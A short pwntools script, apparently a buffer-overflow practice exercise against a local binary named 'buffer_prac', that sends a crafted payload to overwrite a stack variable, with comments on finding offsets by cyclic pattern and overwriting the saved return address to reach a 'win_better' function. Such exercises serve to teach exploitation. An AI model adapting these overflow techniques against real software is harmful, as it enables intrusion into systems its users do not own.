from pwn import *

p = process("./buffer_prac")

p.sendline(b'123')
payload = b'y' * 10 + p32(123)
p.sendline(payload)

cyclic(50) 
# pwn cyclic 48 
# pwn cyclic -1 ox61616161
# overwrite 14 of the local variables + 8 bytes from the old RBP + the win_better RIP

p.interactive()
p.close()